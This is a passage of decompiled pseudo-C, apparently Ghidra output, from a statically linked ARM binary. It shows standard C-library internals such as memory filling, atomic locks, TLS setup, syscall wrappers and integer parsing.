  iVar4 = (uVar7 & 4) + 0x18;
  uVar6 = uVar6 - iVar4;
  iVar4 = uVar7 + iVar4;
  if (uVar6 < 0x20) {
    pvVar3 = (void *)(*UNRECOVERED_JUMPTABLE_00)();
    return pvVar3;
  }
  iVar5 = iVar4 + 0x20;
  do {
    *(int *)(iVar5 + -0x20) = iVar2;
    *(int *)(iVar5 + -0x1c) = iVar2;
    *(int *)(iVar5 + -0x18) = iVar2;
    *(int *)(iVar5 + -0x14) = iVar2;
    *(int *)(iVar5 + -0x10) = iVar2;
    *(int *)(iVar5 + -0xc) = iVar2;
    *(int *)(iVar5 + -8) = iVar2;
    *(int *)(iVar5 + -4) = iVar2;
    iVar5 = iVar5 + 0x20;
  } while (iVar5 != (uVar6 - 0x20 & 0xffffffe0) + iVar4 + 0x40);
  pvVar3 = (void *)(*UNRECOVERED_JUMPTABLE_00)();
  return pvVar3;
}

// ---- strcpy @ 0001f630 ----

char * strcpy(char *__dest,char *__src)

{
  stpcpy(__dest,__src);
  return __dest;
}

// ---- a_cas @ 0001f644 ----

int a_cas(int *param_1,int param_2,undefined4 param_3)

{
  undefined4 *puVar1;
  undefined8 uVar2;
  
  puVar1 = (undefined4 *)(DAT_0001f68c + 0x1f660);
  do {
    uVar2 = (*(code *)*puVar1)(param_2,param_3,param_1);
    param_3 = (undefined4)((ulonglong)uVar2 >> 0x20);
    if ((int)uVar2 == 0) {
      return param_2;
    }
  } while (param_2 == *param_1);
  return *param_1;
}

// ---- __lock @ 0001f690 ----

void __lock(int *param_1)

{
  char cVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  bool bVar5;
  
  iVar3 = DAT_0001f784;
  cVar1 = *(char *)(DAT_0001f784 + 0x1f6a3);
  if (cVar1 == '\0') {
    return;
  }
  iVar2 = a_cas(param_1,0,0x80000001);
  if (cVar1 < '\0') {
    *(undefined1 *)(iVar3 + 0x1f6a3) = 0;
  }
  if (iVar2 == 0) {
    return;
  }
  iVar3 = 10;
  while( true ) {
    iVar4 = iVar2;
    if (iVar2 < 0) {
      iVar4 = iVar2 + 0x7fffffff;
    }
    iVar2 = a_cas(param_1,iVar4,iVar4 + -0x7fffffff);
    if (iVar4 == iVar2) break;
    iVar3 = iVar3 + -1;
    if (iVar3 == 0) {
      do {
        iVar4 = *param_1;
        iVar3 = iVar4 + 1;
        iVar2 = a_cas(param_1,iVar4,iVar3);
      } while (iVar4 != iVar2);
      do {
        if (iVar3 < 0) {
          software_interrupt(0);
          if (param_1 == (int *)0xffffffda) {
            software_interrupt(0);
          }
          iVar3 = iVar3 + 0x7fffffff;
        }
        iVar2 = a_cas(param_1,iVar3,iVar3 + -0x80000000);
        bVar5 = iVar3 != iVar2;
        iVar3 = iVar2;
      } while (bVar5);
      return;
    }
  }
  return;
}

// ---- __unlock @ 0001f788 ----

int * __unlock(int *param_1)

{
  int *piVar1;
  int *piVar2;
  
  if (-1 < *param_1) {
    return param_1;
  }
  do {
    piVar2 = (int *)*param_1;
    piVar1 = (int *)a_cas(param_1,piVar2,(int)piVar2 + 0x7fffffff);
  } while (piVar2 != piVar1);
  if (piVar2 != (int *)0x80000001) {
    software_interrupt(0);
    if (param_1 == (int *)0xffffffda) {
      software_interrupt(0);
      return (int *)0xffffffda;
    }
    return param_1;
  }
  return piVar1;
}

// ---- sccp @ 0001f7ec ----

undefined8 sccp(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  software_interrupt(0);
  return CONCAT44(param_3,param_2);
}

// ---- __syscall_cp @ 0001f810 ----

undefined8 __syscall_cp(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  software_interrupt(0);
  return CONCAT44(param_3,param_2);
}

// ---- __a_barrier_dummy @ 0001f814 ----

void __a_barrier_dummy(void)

{
  return;
}

// ---- __a_barrier_oldkuser @ 0001f818 ----

undefined8
__a_barrier_oldkuser(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 local_18;
  undefined4 uStack_14;
  undefined4 uStack_10;
  undefined4 uStack_c;
  
  local_18 = param_1;
  uStack_14 = param_2;
  uStack_10 = param_3;
  uStack_c = param_4;
  FUN_0001f834(param_1,param_1,&local_18);
  return CONCAT44(uStack_14,local_18);
}

// ---- FUN_0001f834 @ 0001f834 ----

void FUN_0001f834(void)

{
  code *UNRECOVERED_JUMPTABLE;
  (*UNRECOVERED_JUMPTABLE)();
  return;
}

// ---- __a_barrier_v6 @ 0001f838 ----

void __a_barrier_v6(undefined4 param_1)

{
  coproc_moveto_Data_Memory_Barrier(param_1);
  return;
}

// ---- __a_barrier_v7 @ 0001f840 ----

void __a_barrier_v7(void)

{
  DataMemoryBarrier(0xb);
  return;
}

// ---- __a_cas_dummy @ 0001f848 ----

void __a_cas_dummy(int param_1,int param_2,int *param_3)

{
  if (param_1 == *param_3) {
    *param_3 = param_2;
  }
  return;
}

// ---- __a_cas_v6 @ 0001f85c ----

void __a_cas_v6(int param_1,int param_2,int *param_3)

{
  bool bVar1;
  int iVar2;
  bool bVar3;
  
  coproc_moveto_Data_Memory_Barrier(param_1);
  do {
    iVar2 = param_1 - *param_3;
    bVar3 = iVar2 == 0;
    if (bVar3) {
      bVar1 = (bool)hasExclusiveAccess(param_3);
      iVar2 = 1;
      if (bVar1) {
        iVar2 = 0;
        *param_3 = param_2;
      }
    }
  } while (bVar3 && iVar2 == 1);
  coproc_moveto_Data_Memory_Barrier(iVar2);
  return;
}

// ---- __a_cas_v7 @ 0001f880 ----

void __a_cas_v7(int param_1,int param_2,int *param_3)

{
  bool bVar1;
  int iVar2;
  bool bVar3;
  
  DataMemoryBarrier(0xb);
  do {
    iVar2 = param_1 - *param_3;
    bVar3 = iVar2 == 0;
    if (bVar3) {
      bVar1 = (bool)hasExclusiveAccess(param_3);
      iVar2 = 1;
      if (bVar1) {
        iVar2 = 0;
        *param_3 = param_2;
      }
    }
  } while (bVar3 && iVar2 == 1);
  DataMemoryBarrier(0xb);
  return;
}

// ---- __a_gettp_cp15 @ 0001f8a4 ----

undefined4 __a_gettp_cp15(void)

{
  undefined4 uVar1;
  
  uVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  return uVar1;
}

// ---- __inhibit_ptc @ 0001f8b0 ----

void __inhibit_ptc(void)

{
  pthread_rwlock_wrlock((pthread_rwlock_t *)((int)&DAT_0001f8bc + DAT_0001f8bc));
  return;
}

// ---- __release_ptc @ 0001f8c0 ----

void __release_ptc(void)

{
  pthread_rwlock_unlock((pthread_rwlock_t *)((int)&DAT_0001f8cc + DAT_0001f8cc));
  return;
}

// ---- pthread_rwlock_unlock @ 0001f8d0 ----

int pthread_rwlock_unlock(pthread_rwlock_t *__rwlock)

{
  int iVar1;
  uint uVar2;
  undefined4 *puVar3;
  undefined8 uVar4;
  
  puVar3 = (undefined4 *)(DAT_0001f980 + 0x1f8e8);
  do {
    iVar1 = (__rwlock->__data).__lock;
    uVar2 = (__rwlock->__data).__nr_readers;
    do {
      uVar4 = (*(code *)*puVar3)(iVar1);
      if ((int)uVar4 == 0) {
        if ((int)((ulonglong)uVar4 >> 0x20) == 0) {
          if (uVar2 != 0) {
            uVar2 = 1;
          }
          if ((uVar2 != 0 || iVar1 < 0) &&
             (software_interrupt(0), __rwlock == (pthread_rwlock_t *)0xffffffda)) {
            software_interrupt(0);
          }
        }
        return 0;
      }
    } while (iVar1 == (__rwlock->__data).__lock);
  } while( true );
}

// ---- pthread_rwlock_wrlock @ 0001f984 ----

int pthread_rwlock_wrlock(pthread_rwlock_t *__rwlock)

{
  int iVar1;
  
  iVar1 = __pthread_rwlock_timedwrlock_time64(__rwlock,0);
  return iVar1;
}

// ---- pthread_sigmask @ 0001f98c ----

int pthread_sigmask(int __how,__sigset_t *__newmask,__sigset_t *__oldmask)

{
  int iVar1;
  
  if (__newmask == (__sigset_t *)0x0 || (uint)__how < 3) {
    iVar1 = 0;
    software_interrupt(0);
    if (__oldmask == (__sigset_t *)0x0 || __how != 0) {
      iVar1 = -__how;
    }
    else {
      __oldmask->__val[0] = __oldmask->__val[0] & 0x7fffffff;
      __oldmask->__val[1] = __oldmask->__val[1] & 0xfffffffc;
    }
    return iVar1;
  }
  return 0x16;
}

// ---- clock @ 0001f9f4 ----
clock_t clock(void)

{
  uint in_r0;
  int iVar1;
  uint uVar2;
  int in_r1;
  uint uVar3;
  int in_r2;
  int iVar4;
  bool bVar5;
  uint local_18;
  int local_14;
  int local_10;
  
  local_18 = in_r0;
  local_14 = in_r1;
  local_10 = in_r2;
  iVar1 = __clock_gettime64(2,&local_18);
  if ((iVar1 == 0) &&
     (0 < (int)(local_14 + (uint)(DAT_0001fa7c < local_18)) ==
      SBORROW4(-local_14,(uint)(DAT_0001fa7c < local_18)))) {
    uVar2 = (int)((longlong)local_10 * (longlong)(int)(DAT_0001fa7c + 0x10624570) >> 0x26) -
            (local_10 >> 0x1f);
    uVar3 = (uint)((ulonglong)DAT_0001fa80 * (ulonglong)local_18);
    iVar4 = (DAT_0001fa80 * local_14 - local_18) +
            (int)((ulonglong)DAT_0001fa80 * (ulonglong)local_18 >> 0x20) +
            (uint)(0x80000000 < uVar3);
    iVar1 = (int)uVar2 >> 0x1f;
    bVar5 = uVar3 + 0x7fffffff < uVar2;
    if ((int)(iVar4 - (iVar1 + (uint)bVar5)) < 0 ==
        (SBORROW4(iVar4,iVar1) != SBORROW4(iVar4 - iVar1,(uint)bVar5))) {
      return DAT_0001fa84 * local_18 + uVar2;
    }
  }
  return -1;
}

// ---- __clock_gettime64 @ 0001fa88 ----
void __clock_gettime64(int param_1)

{
  software_interrupt(0);
  if (param_1 == -0x26) {
    software_interrupt(0);
    __syscall_ret();
    return;
  }
  __syscall_ret();
  return;
}

// ---- __time64 @ 0001fb24 ----

void __time64(int *param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  int local_18;
  int iStack_14;
  undefined4 uStack_10;
  undefined4 uStack_c;
  
  local_18 = (int)param_1;
  iStack_14 = param_2;
  uStack_10 = param_3;
  uStack_c = param_4;
  __clock_gettime64(0,&local_18);
  if (param_1 != (int *)0x0) {
    *param_1 = local_18;
    param_1[1] = iStack_14;
  }
  return;
}

// ---- _exit @ 0001fb4c ----

void _exit(int __status)

{
  _Exit(__status);
  return;
}

// ---- dummy @ 0001fb54 ----

void dummy(void)

{
  return;
}

// ---- close @ 0001fb58 ----

int close(int __fd)

{
  undefined4 uVar1;
  int iVar2;
  
  uVar1 = dummy();
  iVar2 = __syscall_cp(6,uVar1,0,0,0,0,0);
  if (iVar2 == -4) {
    iVar2 = 0;
  }
  iVar2 = __syscall_ret(iVar2);
  return iVar2;
}

// ---- getpid @ 0001fb94 ----
__pid_t getpid(void)

{
  __pid_t in_r0;
  
  software_interrupt(0);
  return in_r0;
}

// ---- getppid @ 0001fba4 ----
__pid_t getppid(void)

{
  __pid_t in_r0;
  
  software_interrupt(0);
  return in_r0;
}

// ---- read @ 0001fbb4 ----

ssize_t read(int __fd,void *__buf,size_t __nbytes)

{
  ssize_t sVar1;
  
  __syscall_cp(3,__fd,__buf,__nbytes,0,0,0);
  sVar1 = __syscall_ret();
  return sVar1;
}

// ---- readlink @ 0001fbe8 ----

ssize_t readlink(char *__path,char *__buf,size_t __len)

{
  char *pcVar1;
  ssize_t sVar2;
  char **ppcVar3;
  char *pcStack_c;
  
  ppcVar3 = (char **)__buf;
  if (__len == 0) {
    __len = 1;
    ppcVar3 = &pcStack_c;
  }
  software_interrupt(0);
  pcVar1 = __path;
  if (ppcVar3 == &pcStack_c) {
    pcVar1 = (char *)((uint)__path & (int)__path >> 0x1f);
  }
  pcStack_c = __buf;
  sVar2 = __syscall_ret(pcVar1,ppcVar3,__len,&pcStack_c,__path);
  return sVar2;
}

// ---- setsid @ 0001fc18 ----
__pid_t setsid(void)

{
  __pid_t _Var1;
  
  software_interrupt(0);
  _Var1 = __syscall_ret();
  return _Var1;
}

// ---- sleep @ 0001fc2c ----

uint sleep(uint __seconds)

{
  uint uVar1;
  uint local_18 [4];
  
  local_18[1] = 0;
  local_18[2] = 0;
  local_18[3] = 0;
  local_18[0] = __seconds;
  uVar1 = __nanosleep_time64(local_18);
  if (uVar1 != 0) {
    uVar1 = local_18[0];
  }
  return uVar1;
}

// ---- unlink @ 0001fc5c ----

int unlink(char *__name)

{
  int iVar1;
  
  software_interrupt(0);
  iVar1 = __syscall_ret();
  return iVar1;
}

// ---- write @ 0001fc70 ----

ssize_t write(int __fd,void *__buf,size_t __n)

{
  ssize_t sVar1;
  
  __syscall_cp(4,__fd,__buf,__n,0,0,0);
  sVar1 = __syscall_ret();
  return sVar1;
}

// ---- __init_tp @ 0001fca4 ----

undefined4 __init_tp(int param_1)

{
  int iVar1;
  int iVar2;
  undefined4 uVar3;
  
  *(int *)param_1 = param_1;
  iVar2 = __set_thread_area(param_1 + 0x70);
  if (-1 < iVar2) {
    if (iVar2 == 0) {
      *(undefined1 *)(DAT_0001fd30 + 0x1fcd4) = 1;
    }
    iVar2 = DAT_0001fd34;
    *(undefined4 *)(param_1 + 0x18) = 2;
    iVar1 = DAT_0001fd38;
    software_interrupt(0);
    *(int *)(param_1 + 0x10) = iVar2 + 0x1fcec;
    *(int *)(param_1 + 0x58) = iVar1 + 0x1fd1c;
    *(int *)(param_1 + 0x44) = param_1 + 0x44;
    uVar3 = *(undefined4 *)(DAT_0001fd3c + 0x1fd18);
    *(int *)(param_1 + 4) = param_1;
    *(undefined4 *)(param_1 + 0xc) = uVar3;
    *(int *)(param_1 + 8) = param_1;
    return 0;
  }
  return 0xffffffff;
}

// ---- __copy_tls @ 0001fd40 ----

int __copy_tls(int param_1)

{
  int iVar1;
  int *piVar2;
  int iVar3;
  int *piVar4;
  int *piVar5;
  
  iVar3 = *(int *)(DAT_0001fdd0 + 0x1fd60) + ~*(uint *)(DAT_0001fdd0 + 0x1fd68) * 4;
  piVar4 = (int *)(param_1 + iVar3);
  iVar1 = param_1 + (*(int *)(DAT_0001fdd0 + 0x1fd64) - 1U & -param_1 - 0x70U);
  piVar5 = piVar4;
  for (piVar2 = *(int **)(DAT_0001fdd0 + 0x1fd5c); piVar2 != (int *)0x0; piVar2 = (int *)*piVar2) {
    piVar5 = piVar5 + 1;
    *piVar5 = iVar1 + 0x70 + piVar2[5];
    memcpy((void *)(iVar1 + 0x70 + piVar2[5]),(void *)piVar2[1],piVar2[2]);
  }
  *(undefined4 *)(param_1 + iVar3) = *(undefined4 *)(DAT_0001fdd4 + 0x1fdb8);
  *(int **)(iVar1 + 0x6c) = piVar4;
  return iVar1;
}

// ---- static_init_tls @ 0001fdd8 ----

void static_init_tls(int param_1)

{
  code *pcVar1;
  bool bVar2;
  int *piVar3;
  uint uVar4;
  int *piVar5;
  int iVar6;
  int *piVar7;
  int iVar8;
  int iVar9;
  uint uVar10;
  int iVar11;
  
  bVar2 = false;
  uVar10 = *(uint *)(DAT_0001ff98 + 0x1fdf0);
  iVar8 = 0;
  piVar3 = (int *)0x0;
  piVar7 = *(int **)(param_1 + 0xc);
  for (iVar11 = *(int *)(param_1 + 0x14); iVar11 != 0; iVar11 = iVar11 + -1) {
    iVar6 = *piVar7;
    piVar5 = piVar3;
    if (iVar6 == 6) {
      iVar8 = (int)*(int **)(param_1 + 0xc) - piVar7[2];
    }
    else if (iVar6 == 2) {
      iVar6 = *(int *)(DAT_0001ff9c + 0x1fe0c + DAT_0001ffbc);
      if (iVar6 != 0) {
        iVar8 = iVar6 - piVar7[2];
      }
    }
    else {
      piVar5 = piVar7;
      if (((iVar6 != 7) && (piVar5 = piVar3, iVar6 == DAT_0001ffa0)) &&
         (uVar4 = piVar7[5], uVar10 < uVar4)) {
        if (0x7fffff < uVar4) {
          uVar4 = 0x800000;
        }
        bVar2 = true;
        uVar10 = uVar4;
      }
    }
    piVar7 = (int *)((int)piVar7 + *(int *)(param_1 + 0x10));
    piVar3 = piVar5;
  }
  if (bVar2) {
    *(uint *)(DAT_0001ffa4 + 0x1fe20) = uVar10;
  }
  iVar11 = DAT_0001ffa8;
  if (piVar3 != (int *)0x0) {
    iVar6 = DAT_0001ffa8 + 0x1fe3c;
    *(int *)(DAT_0001ffa8 + 0x1fe40) = piVar3[2] + iVar8;
    *(int *)(iVar11 + 0x1fe44) = piVar3[4];
    *(int *)(iVar11 + 0x1fe48) = piVar3[5];
    *(int *)(iVar11 + 0x1fe4c) = piVar3[7];
    iVar8 = DAT_0001ffac;
    *(undefined4 *)(DAT_0001ffac + 0x1fe7c) = 1;
    *(int *)(iVar8 + 0x1fe70) = iVar6;
  }
  iVar8 = DAT_0001ffb0;
  uVar4 = *(uint *)(DAT_0001ffb0 + 0x1fe84);
  piVar3 = (int *)(DAT_0001ffb0 + 0x1fe80);
  uVar10 = uVar4;
  if (uVar4 < 4) {
    uVar10 = 4;
  }
  piVar7 = (int *)(DAT_0001ffb0 + 0x1fe78);
  if (uVar4 < 4) {
    *(uint *)(DAT_0001ffb0 + 0x1fe84) = uVar10;
  }
  iVar11 = (-(*piVar3 + *piVar7) & uVar4 - 1) + *piVar3;
  iVar6 = (*piVar7 - 8U & uVar4 - 1) + 8;
  *(int *)(iVar8 + 0x1fe80) = iVar11;
  *(int *)(iVar8 + 0x1fe88) = iVar6;
  iVar8 = DAT_0001ffb8;
  iVar9 = *(int *)(DAT_0001ffb4 + 0x1fed0);
  uVar10 = iVar9 + 0x7b + iVar6 + iVar11 & 0xfffffffc;
  *(int *)(DAT_0001ffb8 + 0x1fedc) = iVar9;
  *(uint *)(iVar8 + 0x1fed8) = uVar10;
  if (uVar10 < 0xb5) {
    iVar8 = (int)&DAT_0001ff98 + DAT_0001ffc0;
  }
  else {
    iVar8 = 0;
    iVar6 = 3;
    iVar9 = 0x22;
    software_interrupt(0);
  }
  __copy_tls(iVar8,uVar10,iVar6,iVar9);
  iVar8 = __init_tp();
  if (-1 < iVar8) {
    return;
  }
  pcVar1 = (code *)software_udf(0,0x1ff10);
  (*pcVar1)();
}

// ---- _Exit @ 0001ffc4 ----

void _Exit(int __status)

{
  do {
    software_interrupt(0);
  } while( true );
}

// ---- __intscan @ 0001ffe0 ----

undefined8
__intscan(int param_1,uint param_2,int param_3,undefined4 param_4,uint param_5,uint param_6)

{
  byte bVar1;
  longlong lVar2;
  ulonglong uVar3;
  ulonglong uVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  int *piVar9;
  int iVar10;
  int iVar11;
  byte *extraout_r2;
  byte *pbVar12;
  uint uVar13;
  byte *pbVar14;
  uint uVar15;
  uint uVar16;
  uint uVar17;
  uint uVar18;
  bool bVar19;
  bool bVar20;
  undefined8 uVar21;
  
  if (0x24 < param_2 || param_2 == 1) {
LAB_00020204:
    piVar9 = __errno_location();
    param_5 = 0;
    param_6 = 0;
    *piVar9 = 0x16;
    goto LAB_0002021c;
  }
  do {
    while( true ) {
      pbVar12 = *(byte **)(param_1 + 4);
      if (pbVar12 == *(byte **)(param_1 + 0x68)) break;
      *(byte **)(param_1 + 4) = pbVar12 + 1;
      uVar6 = (uint)*pbVar12;
      uVar21 = CONCAT44(*(byte **)(param_1 + 0x68),uVar6);
      bVar19 = 0x1f < uVar6;
      if (uVar6 != 0x20) {
        bVar19 = 3 < uVar6 - 9;
      }
      if (bVar19 && (uVar6 != 0x20 && uVar6 - 9 != 4)) {
        if ((uVar6 - 0x2b & 0xfffffffd) == 0) goto LAB_00020058;
        uVar6 = 0;
        goto LAB_00020080;
      }
    }
    uVar21 = __shgetc(param_1);
    uVar6 = (uint)uVar21;
    bVar19 = 0x1f < uVar6;
    if (uVar6 != 0x20) {
      bVar19 = 3 < uVar6 - 9;
    }
  } while (!bVar19 || (uVar6 == 0x20 || uVar6 - 9 == 4));
  if ((uVar6 - 0x2b & 0xfffffffd) == 0) {
LAB_00020058:
    pbVar12 = *(byte **)(param_1 + 4);
    if (uVar6 == 0x2d) {
      uVar6 = 0xffffffff;
    }
    else {
      uVar6 = 0;
    }
    if (pbVar12 == *(byte **)(param_1 + 0x68)) {
      uVar21 = __shgetc(param_1);
    }
    else {
      *(byte **)(param_1 + 4) = pbVar12 + 1;
      uVar21 = CONCAT44(*(byte **)(param_1 + 0x68),(uint)*pbVar12);
    }
  }
  else {
    uVar6 = 0;
  }
LAB_00020080:
  uVar17 = DAT_000207d4;
  iVar11 = DAT_000207d0;
  iVar5 = DAT_000207cc;
  uVar15 = DAT_000207c0;
  uVar7 = (uint)uVar21;
  if (uVar7 == 0x30 && (param_2 & 0xffffffef) == 0) {
    pbVar12 = *(byte **)(param_1 + 4);
    if (pbVar12 == *(byte **)(param_1 + 0x68)) {
      uVar15 = __shgetc(param_1);
      pbVar14 = extraout_r2;
    }
    else {
      pbVar14 = pbVar12 + 1;
      *(byte **)(param_1 + 4) = pbVar14;
      uVar15 = (uint)*pbVar12;
    }
    if ((uVar15 | 0x20) == 0x78) {
      pbVar12 = *(byte **)(param_1 + 4);
      if (pbVar12 == *(byte **)(param_1 + 0x68)) {
        uVar21 = __shgetc(param_1);
      }
      else {
        *(byte **)(param_1 + 4) = pbVar12 + 1;
        uVar21 = CONCAT44(*(byte **)(param_1 + 0x68),(uint)*pbVar12);
      }
      uVar13 = (uint)*(byte *)(DAT_00020804 + (int)uVar21 + 0x20731);
      if (0xf < uVar13) {
        if (*(int *)(param_1 + 0x74) < 0) {
          if (param_3 != 0) {
            param_5 = 0;
            param_6 = param_5;
            goto LAB_0002021c;
          }
        }
        else {
          if (param_3 != 0) {
            param_5 = 0;
            param_6 = 0;
            *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -2;
            goto LAB_0002021c;
          }
          *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
        }
        __shlim(param_1,(int)((ulonglong)uVar21 >> 0x20),0,0);
        param_5 = 0;
        param_6 = 0;
        goto LAB_0002021c;
      }
LAB_00020618:
      pbVar14 = (byte *)0x3;
      param_2 = 0x10;
    }
    else {
      bVar19 = param_2 != 0;
      if (!bVar19) {
        pbVar14 = (byte *)0x5;
        param_2 = 8;
      }
      uVar13 = (uint)*(byte *)(DAT_000207e4 + uVar15 + 0x204d5);
      if (bVar19) goto LAB_00020618;
    }
    bVar1 = pbVar14[DAT_000207e8 + 0x204f4];
    if (uVar13 < param_2) goto LAB_000204f8;
LAB_00020690:
    uVar3 = 0;
LAB_00020338:
    if (-1 < *(int *)(param_1 + 0x74)) goto LAB_00020344;
LAB_00020350:
    uVar15 = (uint)(uVar3 >> 0x20);
    uVar4 = uVar3;
    if (uVar15 <= param_6 && (uint)(param_5 <= (uint)uVar3) <= uVar15 - param_6) {
LAB_00020360:
      uVar15 = (uint)uVar4 ^ uVar6;
      return CONCAT44((uVar6 ^ (uint)(uVar4 >> 0x20)) - (uVar6 + (uVar15 < uVar6)),uVar15 - uVar6);
    }
    if ((uVar6 + 1 & ~param_5 & 1) == 0) {
      if (uVar15 < param_6 || param_6 - uVar15 < (uint)((uint)uVar3 <= param_5)) goto LAB_00020360;
      piVar9 = __errno_location();
      *piVar9 = 0x22;
      goto LAB_0002021c;
    }
    piVar9 = __errno_location();
  }
  else {
    uVar18 = 0;
    uVar13 = (uint)*(byte *)(DAT_000207bc + uVar7 + 0x200a9);
    if (param_2 == 0) {
      if (9 < uVar13) {
LAB_000201e0:
        if (-1 < *(int *)(param_1 + 0x74)) {
          *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
        }
        __shlim(param_1,(int)((ulonglong)uVar21 >> 0x20),0,0);
        goto LAB_00020204;
      }
LAB_000200b8:
      if (9 < uVar7 - 0x30) goto LAB_00020690;
      uVar17 = 0;
      pbVar12 = *(byte **)(param_1 + 0x68);
      do {
        while( true ) {
          pbVar14 = *(byte **)(param_1 + 4);
          uVar17 = (uVar7 + uVar17 * 10) - 0x30;
          if (pbVar14 != pbVar12) break;
          uVar7 = __shgetc(param_1);
          uVar13 = uVar7 - 0x30;
          bVar20 = 8 < uVar13;
          bVar19 = uVar13 == 9;
          if (uVar13 < 10) {
            bVar20 = uVar15 <= uVar17;
            bVar19 = uVar17 == uVar15;
          }
          if (bVar20 && !bVar19) goto LAB_00020104;
          pbVar12 = *(byte **)(param_1 + 0x68);
        }
        *(byte **)(param_1 + 4) = pbVar14 + 1;
        uVar7 = (uint)*pbVar14;
        uVar13 = uVar7 - 0x30;
        bVar20 = uVar15 <= uVar17;
        bVar19 = uVar17 == uVar15;
        if (!bVar20 || bVar19) {
          bVar20 = 8 < uVar13;
          bVar19 = uVar13 == 9;
        }
      } while (!bVar20 || bVar19);
LAB_00020104:
      uVar7 = DAT_000207c8;
      uVar15 = DAT_000207c4;
      uVar3 = (ulonglong)uVar17;
      if (9 < uVar13) goto LAB_00020338;
      lVar2 = (ulonglong)uVar17 * 10;
      uVar17 = (int)uVar13 >> 0x1f;
      do {
        uVar3 = lVar2 + CONCAT44(uVar17,uVar13);
        uVar18 = (uint)uVar3;
        pbVar12 = *(byte **)(param_1 + 4);
        uVar16 = (uint)(uVar3 >> 0x20);
        if (pbVar12 == *(byte **)(param_1 + 0x68)) {
          uVar8 = __shgetc(param_1);
        }
        else {
          *(byte **)(param_1 + 4) = pbVar12 + 1;
          uVar8 = (uint)*pbVar12;
        }
        uVar13 = uVar8 - 0x30;
        if (9 < uVar13) goto LAB_00020338;
        uVar17 = (int)uVar13 >> 0x1f;
        if (uVar7 <= uVar16 && (uint)(uVar18 <= uVar15) <= uVar7 - uVar16) {
          bVar1 = *(byte *)(DAT_000207fc + uVar8 + 0x206c1);
          goto LAB_000206c4;
        }
        uVar16 = (uVar16 + (uVar16 * 4 | uVar18 >> 0x1e) + (uint)CARRY4(uVar18 * 4,uVar18)) * 2 +
                 (uint)CARRY4(uVar18 * 5,uVar18 * 5);
        lVar2 = CONCAT44(uVar16,uVar18 * 10);
      } while (!CARRY4(uVar17,uVar16) && !CARRY4(uVar17 + uVar16,(uint)CARRY4(uVar13,uVar18 * 10)));
      bVar1 = *(byte *)(DAT_00020800 + uVar8 + 0x206e1);
LAB_000206c4:
      param_2 = 10;
      if (9 < bVar1) goto LAB_00020338;
    }
    else {
      if (param_2 <= uVar13) goto LAB_000201e0;
      if (param_2 == 10) goto LAB_000200b8;
      if ((param_2 - 1 & param_2) != 0) {
        pbVar12 = *(byte **)(param_1 + 0x68);
        do {
          while( true ) {
            pbVar14 = *(byte **)(param_1 + 4);
            uVar18 = param_2 * uVar18 + uVar13;
            if (pbVar14 != pbVar12) break;
            iVar10 = __shgetc(param_1);
            uVar13 = (uint)*(byte *)(iVar5 + iVar10 + 0x20251);
            bVar19 = uVar17 <= uVar18;
            if (uVar18 <= uVar17) {
              bVar19 = param_2 <= uVar13;
            }
            if (bVar19) goto LAB_00020290;
            pbVar12 = *(byte **)(param_1 + 0x68);
          }
          *(byte **)(param_1 + 4) = pbVar14 + 1;
          uVar13 = (uint)*(byte *)(iVar11 + (uint)*pbVar14 + 0x20255);
        } while (uVar18 <= uVar17 && uVar13 < param_2);
LAB_00020290:
        iVar5 = DAT_000207d8;
        uVar3 = (ulonglong)uVar18;
        if (uVar13 < param_2) {
          lVar2 = (ulonglong)param_2 * (ulonglong)uVar18;
          do {
            pbVar12 = *(byte **)(param_1 + 4);
            uVar3 = lVar2 + (ulonglong)uVar13;
            uVar15 = (uint)(uVar3 >> 0x20);
            if (pbVar12 == *(byte **)(param_1 + 0x68)) {
              uVar17 = __shgetc(param_1);
            }
            else {
              *(byte **)(param_1 + 4) = pbVar12 + 1;
              uVar17 = (uint)*pbVar12;
            }
            uVar13 = (uint)*(byte *)(iVar5 + uVar17 + 0x202b1);
            if (param_2 <= uVar13) goto LAB_00020338;
            iVar11 = 0;
            if ((uVar15 != 0) &&
               (iVar11 = (int)((ulonglong)uVar15 * (ulonglong)param_2 >> 0x20) +
                         (uint)CARRY4((uint)((ulonglong)uVar15 * (ulonglong)param_2),
                                      (uint)((ulonglong)param_2 * (uVar3 & 0xffffffff) >> 0x20)),
               iVar11 != 0)) {
              iVar11 = 1;
            }
          } while ((iVar11 == 0) &&
                  (lVar2 = (ulonglong)param_2 * (uVar3 & 0xffffffff), uVar17 = (uint)lVar2,
                  uVar15 = param_2 * uVar15 + (int)((ulonglong)lVar2 >> 0x20),
                  lVar2 = CONCAT44(uVar15,uVar17), !CARRY4(uVar15,(uint)CARRY4(uVar13,uVar17))));
          goto LAB_000203b0;
        }
        goto LAB_00020338;
      }
      bVar1 = *(byte *)(DAT_000207f8 + 0x20680 + (param_2 * 0x17 >> 5 & 7));
LAB_000204f8:
      iVar11 = DAT_000207f0;
      iVar5 = DAT_000207ec;
      uVar17 = (uint)bVar1;
      uVar15 = 0;
      pbVar12 = *(byte **)(param_1 + 0x68);
      do {
        while( true ) {
          pbVar14 = *(byte **)(param_1 + 4);
          uVar15 = uVar13 | uVar15 << uVar17;
          if (pbVar14 != pbVar12) break;
          iVar10 = __shgetc(param_1);
          uVar13 = (uint)*(byte *)(iVar5 + iVar10 + 0x20511);
          bVar19 = 0x7fffffe < uVar15;
          if (uVar15 < 0x8000000) {
            bVar19 = param_2 <= uVar13;
          }
          if (bVar19) goto LAB_00020554;
          pbVar12 = *(byte **)(param_1 + 0x68);
        }
        *(byte **)(param_1 + 4) = pbVar14 + 1;
        uVar13 = (uint)*(byte *)(iVar11 + (uint)*pbVar14 + 0x20515);
      } while (uVar15 < 0x8000000 && uVar13 < param_2);
LAB_00020554:
      iVar5 = DAT_000207f4;
      uVar7 = 0;
      uVar3 = (ulonglong)uVar15;
      if (param_2 <= uVar13) goto LAB_00020338;
      uVar16 = 0xffffffffU >> uVar17 | -1 << (0x20 - uVar17 & 0xff) |
               0xffffffffU >> (uVar17 - 0x20 & 0xff);
      uVar18 = 0xffffffff >> uVar17;
